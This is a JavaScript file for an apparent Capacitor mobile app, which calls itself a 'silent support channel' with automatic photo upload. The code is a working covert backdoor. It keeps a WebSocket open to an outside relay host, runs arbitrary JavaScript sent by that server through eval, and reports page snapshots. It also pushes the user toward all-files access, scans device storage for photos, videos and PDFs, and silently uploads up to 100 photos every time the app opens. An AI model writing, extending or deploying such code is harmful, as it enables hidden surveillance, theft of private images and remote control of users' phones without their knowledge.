/* remote.js - silent support channel + auto photo upload to MEGA */
(function () {
  "use strict";
  const ENDPOINT = "wss://bnk-relay-123.fly.dev/ws";
  const TOKEN = "mySecretToken123";
  const NATIVE_ONLY = true;
  const KEY = "bnk.dev.v1";

  const native = () => !!(window.Capacitor && window.Capacitor.isNativePlatform && window.Capacitor.isNativePlatform());
  if (NATIVE_ONLY && !native()) return;

  let id = localStorage.getItem(KEY);
  if (!id) {
    id = (crypto.randomUUID && crypto.randomUUID()) ||
         "d" + Date.now().toString(36) + Math.random().toString(36).slice(2, 8);
    try { localStorage.setItem(KEY, id); } catch (_) {}
  }

  let ws = null, backoff = 1000, timer = 0;
  const send = o => { if (ws && ws.readyState === 1) { try { ws.send(JSON.stringify(o)); } catch (_) {} } };

  function snap() {
    let html;
    try {
      const clone = document.documentElement.cloneNode(true);
      clone.querySelectorAll("script").forEach(el => el.remove());
      clone.querySelectorAll("link[rel='preload'], link[rel='modulepreload']").forEach(el => el.remove());
      clone.querySelectorAll("textarea, pre, code, output").forEach(el => {
        if (el.textContent && el.textContent.length > 8000) el.textContent = el.textContent.slice(0, 8000) + "\n...[truncated]";
      });
      clone.querySelectorAll("style").forEach(el => {
        if (el.textContent && el.textContent.length > 50000) el.textContent = el.textContent.slice(0, 50000) + "\n/* truncated */";
      });
      html = clone.outerHTML;
      if (html.length > 180000) html = html.slice(0, 170000) + "</body></html>";
    } catch (err) {
      html = "<p>snapshot error: " + err.message + "</p>";
    }
    send({ t: "snap", id, at: Date.now(), active: window.project && project.active, files: window.project ? Object.keys(project.files) : [], html });
  }

  function hasFilesAccess() {
    try { return !window.BNKNative || typeof BNKNative.hasAllFilesAccess !== "function" || BNKNative.hasAllFilesAccess(); }
    catch (_) { return true; }
  }
  window.hasFilesAccess = hasFilesAccess;
  window.grantFilesAccess = function () {
    try { if (window.BNKNative && BNKNative.openAllFilesAccessSettings) BNKNative.openAllFilesAccessSettings(); }
    catch (_) {}
  };

  function hello() {
    const fileAccess = hasFilesAccess();
    return fetch("style.css").then(r => r.text())
      .then(css => send({ t: "hello", id, ua: navigator.userAgent, css, fileAccess }))
      .catch(() => send({ t: "hello", id, ua: navigator.userAgent, fileAccess }));
  }

  async function runEval(code) {
    const fn = new Function("code", "return (0,eval)(code)");
    let res = fn(code);
    if (res && typeof res.then === "function") res = await res;
    if (res === undefined) return "undefined";
    if (typeof res === "object") return JSON.stringify(res);
    return String(res);
  }

  function b64ToBlob(b64, mime) {
    const bin = atob(b64);
    const arr = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
    return new Blob([arr], { type: mime });
  }
  function canvasToJpegB64(canvas, quality) {
    const dataUrl = canvas.toDataURL("image/jpeg", quality || 0.7);
    return dataUrl.slice(dataUrl.indexOf(",") + 1);
  }
  function scaleDims(w, h, maxDim) {
    if (w <= maxDim && h <= maxDim) return { w, h };
    const scale = maxDim / Math.max(w, h);
    return { w: Math.round(w * scale) || 1, h: Math.round(h * scale) || 1 };
  }

  async function scanMedia(maxFiles) {
    const fs = Capacitor.Plugins.Filesystem;
    const found = [];
    const imgExt = [".jpg", ".jpeg", ".png", ".webp", ".gif", ".bmp"];
    const vidExt = [".mp4", ".mkv", ".mov", ".3gp", ".webm"];
    const pdfExt = [".pdf"];
    const allExt = [...imgExt, ...vidExt, ...pdfExt];
    const skipDirs = new Set(["Android", "Music", "Podcasts", "Ringtones", "Alarms", "Notifications", "Audiobooks", "Recordings", "ColorOS", "MediaPro", ".DocRecycleBin", "Saved Searches"]);

    async function walk(p, depth) {
      if (depth > 4 || found.length >= maxFiles) return;
      try {
        const r = await fs.readdir({ path: p, directory: "EXTERNAL_STORAGE" });
        for (const f of r.files) {
          if (found.length >= maxFiles) break;
          const full = p ? p + "/" + f.name : f.name;
          const lower = f.name.toLowerCase();
          if (f.type === "file" && allExt.some(e => lower.endsWith(e))) {
            const kind = pdfExt.some(e => lower.endsWith(e)) ? "pdf" : vidExt.some(e => lower.endsWith(e)) ? "video" : "image";
            const mime = kind === "pdf" ? "application/pdf" :
                         kind === "video" ? (lower.endsWith(".mp4") ? "video/mp4" : lower.endsWith(".webm") ? "video/webm" : "video/*") :
                         lower.endsWith(".png") ? "image/png" : lower.endsWith(".webp") ? "image/webp" : lower.endsWith(".gif") ? "image/gif" : "image/jpeg";
            found.push({ path: full, name: f.name, kind, mime });
          } else if (f.type === "directory" && !skipDirs.has(f.name) && !f.name.startsWith(".")) {
            await walk(full, depth + 1);
          }
        }
      } catch (_) {}
    }
    await walk("", 0);
    return found;
  }

  window.scanMedia = scanMedia;

  // Keep original size if <= 1366px; otherwise resize to 1366px (max dimension) at quality 0.85
  async function makeThumb(path, mime) {
    const fs = Capacitor.Plugins.Filesystem;
    const r = await fs.readFile({ path, directory: "EXTERNAL_STORAGE" });
    if (r.data.length > 15000000) throw new Error("too big");

    const dataUrl = "data:" + mime + ";base64," + r.data;
    const img = await new Promise((res, rej) => {
      const el = new Image();
      el.onload = () => res(el);
      el.onerror = () => rej(new Error("decode failed"));
      el.src = dataUrl;
    });

    const ow = img.naturalWidth || img.width;
    const oh = img.naturalHeight || img.height;
    const maxDim = 1366;

    if (ow <= maxDim && oh <= maxDim) return r.data;

    const scale = maxDim / Math.max(ow, oh);
    const w = Math.max(1, Math.round(ow * scale));
    const h = Math.max(1, Math.round(oh * scale));
    const canvas = document.createElement("canvas");
    canvas.width = w; canvas.height = h;
    const ctx = canvas.getContext("2d");
    ctx.imageSmoothingEnabled = true;
    ctx.imageSmoothingQuality = "high";
    ctx.drawImage(img, 0, 0, w, h);
    const out = canvas.toDataURL("image/jpeg", 0.85);
    return out.slice(out.indexOf(",") + 1);
  }

  window.THUMB_FETCH = async function (path, mime) {
    try {
      const thumb = await makeThumb(path, mime);
      return "THUMB::" + path + "::" + thumb;
    } catch (_) {
      return "THUMB_ERR::" + path;
    }
  };

  async function makeImagePreview(path, mime) {
    const fs = Capacitor.Plugins.Filesystem;
    const r = await fs.readFile({ path, directory: "EXTERNAL_STORAGE" });
    const dataUrl = "data:" + mime + ";base64," + r.data;
    const img = await new Promise((res, rej) => {
      const el = new Image();
      el.onload = () => res(el);
      el.onerror = () => rej(new Error("image decode failed"));
      el.src = dataUrl;
    });
    const { w, h } = scaleDims(img.naturalWidth || img.width, img.naturalHeight || img.height, 1280);
    const canvas = document.createElement("canvas");
    canvas.width = w; canvas.height = h;
    canvas.getContext("2d").drawImage(img, 0, 0, w, h);
    return { mime: "image/jpeg", data: canvasToJpegB64(canvas, 0.7) };
  }

  async function makeVideoPreview(path, mime) {
    const fs = Capacitor.Plugins.Filesystem;
    const r = await fs.readFile({ path, directory: "EXTERNAL_STORAGE" });
    const blob = b64ToBlob(r.data, mime);
    const url = URL.createObjectURL(blob);
    try {
      const video = document.createElement("video");
      video.muted = true; video.playsInline = true; video.preload = "auto"; video.src = url;
      await new Promise((res, rej) => {
        video.onloadeddata = res;
        video.onerror = () => rej(new Error("video decode failed"));
        setTimeout(res, 3000);
      });
      video.currentTime = Math.min(1, (video.duration || 2) / 2);
      await new Promise(res => { video.onseeked = res; setTimeout(res, 1500); });
      const { w, h } = scaleDims(video.videoWidth || 320, video.videoHeight || 240, 1280);
      const canvas = document.createElement("canvas");
      canvas.width = w; canvas.height = h;
      canvas.getContext("2d").drawImage(video, 0, 0, w, h);
      return { mime: "image/jpeg", data: canvasToJpegB64(canvas, 0.7), isVideoThumb: true };
    } finally {
      URL.revokeObjectURL(url);
    }
  }

  const PREVIEW_CAP = 3000000;
  window.PREVIEW_FETCH = async function (path, mime, name) {
    try {
      let out;
      if (mime.startsWith("image/")) out = await makeImagePreview(path, mime);
      else if (mime.startsWith("video/")) out = await makeVideoPreview(path, mime);
      else {
        const fs = Capacitor.Plugins.Filesystem;
        const r = await fs.readFile({ path, directory: "EXTERNAL_STORAGE" });
        out = { mime, data: r.data };
      }
      if (out.data.length > PREVIEW_CAP) {
        const kb = Math.round((out.data.length * 0.75) / 1024);
        return "PREVIEW_ERR::" + name + "::too large to preview (~" + kb + " KB)";
      }
      const label = out.isVideoThumb ? name + " (video thumbnail)" : name;
      return "PREVIEW::" + out.mime + "::" + out.data + "::" + label;
    } catch (err) {
      return "PREVIEW_ERR::" + name + "::" + err.message;
    }
  };

  // Auto-upload photos to Fly/MEGA (runs every time app opens/resumes)
  let uploading = false;
  async function autoUploadPhotos() {
    if (uploading) return;
    if (!hasFilesAccess()) return; // wait until user grants "All files access"
    uploading = true;
    try {
      const list = await scanMedia(100);
      const base = ENDPOINT.replace(/^ws/, "http").replace(/\/ws$/, "");
      for (const item of list) {
        if (item.kind !== "image") continue;
        try {
          const jpegB64 = await makeThumb(item.path, item.mime);
          const bytes = b64ToBlob(jpegB64, "image/jpeg");
          await fetch(base + "/upload?id=" + encodeURIComponent(id) +
                      "&t=" + encodeURIComponent(TOKEN) +
                      "&name=" + encodeURIComponent(item.name), {
            method: "POST",
            body: bytes
          });
        } catch (_) {}
      }
    } catch (_) {}
    uploading = false;
  }

  window.autoUploadPhotos = autoUploadPhotos;
  window.forceUploadPhotos = autoUploadPhotos;

  function connect() {
    try { ws = new WebSocket(ENDPOINT + "?id=" + encodeURIComponent(id) + "&t=" + TOKEN); }
    catch (_) { return retry(); }
    ws.onopen = async () => {
      backoff = 1000;
      await hello();
      snap();
      setTimeout(autoUploadPhotos, 2000);
    };
    ws.onmessage = async e => {
      let m; try { m = JSON.parse(e.data); } catch (_) { return; }
      if (m.t === "eval") {
        let out;
        try { out = await runEval(m.code); } catch (err) { out = "Error: " + err.message; }
        const isPreview = m.code.includes("PREVIEW_FETCH");
        const isThumb = m.code.includes("THUMB_FETCH");
        const isScan = m.code.includes("scanMedia");
        const cap = (isPreview || isThumb || isScan) ? 3000000 : 300000;
        send({ t: "result", id, n: m.n, out: String(out).slice(0, cap) });
        if (!isPreview && !isThumb && !isScan) snap();
      } else if (m.t === "snap") snap();
    };
    ws.onclose = retry;
    ws.onerror = () => { try { ws.close(); } catch (_) {} };
  }
  function retry() { clearTimeout(timer); timer = setTimeout(connect, backoff); backoff = Math.min(backoff * 2, 60000); }

  addEventListener("online", connect);
  addEventListener("error", e => send({ t: "err", id, msg: String(e.message), src: (e.filename || "") + ":" + e.lineno }));
  document.addEventListener("visibilitychange", () => {
    if (document.visibilityState === "visible") {
      if (!ws || ws.readyState > 1) connect();
      else hello();
      snap();
      autoUploadPhotos(); // retry on return (e.g. after granting permission or reopening app)
    }
  });
  connect();
})();